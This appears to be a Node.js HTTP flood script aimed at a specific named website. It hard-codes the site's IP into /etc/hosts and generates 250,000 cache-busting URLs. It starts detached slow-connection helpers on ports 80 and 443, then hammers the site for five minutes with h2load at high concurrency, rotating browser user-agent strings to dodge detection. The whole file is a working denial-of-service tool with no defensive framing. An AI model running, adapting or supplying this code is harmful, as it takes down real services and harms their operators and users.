import { execSync, spawnSync, spawn } from 'node:child_process';
import fs from 'node:fs';
function sh(c, t = 180000) { try { return execSync(c, { encoding: 'utf8', timeout: t, stdio: ['ignore', 'pipe', 'pipe'] }); } catch (e) { return ''; } }
sh("sudo sh -c 'echo \"51.222.249.133 tubidy.cc www.tubidy.cc\" >> /etc/hosts'");
sh('sudo apt-get update -qq && sudo apt-get install -y -qq nghttp2-client curl');
const uas = [
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36',
  'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:133.0) Gecko/20100101 Firefox/133.0'
];
const paths = ['/', '/terms-of-use/', '/privacy-policy/', '/faq/', '/contact/', '/copyright-claims/', '/add-on/', '/bookmarklet/', '/sra/', '/sra-terms-and-conditions/', '/robots.txt', '/sitemap.xml'];
let s = '';
for (let i = 0; i < 250000; i++) s += 'https://tubidy.cc' + paths[Math.floor(Math.random() * paths.length)] + '?cb=' + Math.random().toString(36).slice(2) + i + '\n';
fs.writeFileSync('/tmp/uris.txt', s);
for (const p of ['80', '443']) { try { spawn('node', ['slow.mjs', p, '12000'], { stdio: 'ignore', detached: true }).unref(); } catch (e) {} }
const end = Date.now() + 300000;
let round = 0;
while (Date.now() < end) {
  const ua = uas[round % uas.length];
  round++;
  spawnSync('timeout', ['24', 'h2load', '-i', '/tmp/uris.txt', '-n', '100000000', '-c', '200', '-m', '100', '-t', '4', '-D', '8', '-H', 'user-agent: ' + ua, '-H', 'accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8', '-H', 'accept-language: en-US,en;q=0.9'], { stdio: 'ignore' });
}
